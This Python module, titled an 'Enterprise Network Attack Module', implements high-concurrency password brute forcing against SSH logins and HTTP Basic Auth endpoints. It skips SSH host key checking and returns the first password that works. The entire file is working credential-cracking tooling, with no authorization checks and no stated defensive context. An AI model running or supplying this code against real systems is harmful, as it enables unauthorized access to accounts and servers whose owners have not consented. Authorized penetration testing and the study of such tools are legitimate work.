"""
Enterprise Network Attack Module
Uses asyncio and aiohttp/asyncssh for high-performance network brute forcing.
"""
import asyncio
import logging
from typing import List, Dict, Any, Optional
from pydantic import BaseModel
import aiohttp
import asyncssh

logger = logging.getLogger(__name__)

class TargetConfig(BaseModel):
    host: str
    port: int
    service: str
    username: str
    timeout: int = 5
    max_concurrent: int = 50

class AttackResult(BaseModel):
    success: bool
    host: str
    port: int
    username: str
    password: Optional[str] = None
    service: str

class NetworkAttacker:
    """High-performance asynchronous network attacker."""

    @staticmethod
    async def _try_ssh(target: TargetConfig, password: str) -> bool:
        """Attempt SSH login."""
        try:
            async with asyncssh.connect(
                target.host,
                port=target.port,
                username=target.username,
                password=password,
                known_hosts=None,
                login_timeout=target.timeout
            ):
                return True
        except (asyncssh.Error, OSError):
            return False

    @staticmethod
    async def _try_http_basic(target: TargetConfig, password: str, session: aiohttp.ClientSession) -> bool:
        """Attempt HTTP Basic Auth login."""
        url = f"http://{target.host}:{target.port}"
        auth = aiohttp.BasicAuth(target.username, password)
        try:
            async with session.get(url, auth=auth, timeout=target.timeout) as response:
                if response.status not in [401, 403]:
                    return True
        except aiohttp.ClientError:
            pass
        return False

    async def run_ssh_brute(self, target: TargetConfig, passwords: List[str]) -> AttackResult:
        """Run SSH brute force attack concurrently."""
        logger.info(f"Starting SSH attack on {target.host}:{target.port} with {len(passwords)} passwords")
        
        sem = asyncio.Semaphore(target.max_concurrent)
        
        async def bounded_try(pwd: str):
            async with sem:
                if await self._try_ssh(target, pwd):
                    return pwd
                return None

        tasks = [asyncio.create_task(bounded_try(pwd)) for pwd in passwords]
        
        for task in asyncio.as_completed(tasks):
            res = await task
            if res:
                # Cancel remaining tasks
                for t in tasks:
                    t.cancel()
                return AttackResult(
                    success=True, host=target.host, port=target.port,
                    username=target.username, password=res, service='ssh'
                )
                
        return AttackResult(
            success=False, host=target.host, port=target.port,
            username=target.username, service='ssh'
        )

    async def run_http_brute(self, target: TargetConfig, passwords: List[str]) -> AttackResult:
        """Run HTTP Basic Auth brute force attack concurrently."""
        logger.info(f"Starting HTTP attack on {target.host}:{target.port} with {len(passwords)} passwords")
        
        sem = asyncio.Semaphore(target.max_concurrent)
        
        async with aiohttp.ClientSession() as session:
            async def bounded_try(pwd: str):
                async with sem:
                    if await self._try_http_basic(target, pwd, session):
                        return pwd
                    return None

            tasks = [asyncio.create_task(bounded_try(pwd)) for pwd in passwords]
            
            for task in asyncio.as_completed(tasks):
                res = await task
                if res:
                    for t in tasks:
                        t.cancel()
                    return AttackResult(
                        success=True, host=target.host, port=target.port,
                        username=target.username, password=res, service='http'
                    )
                    
        return AttackResult(
            success=False, host=target.host, port=target.port,
            username=target.username, service='http'
        )
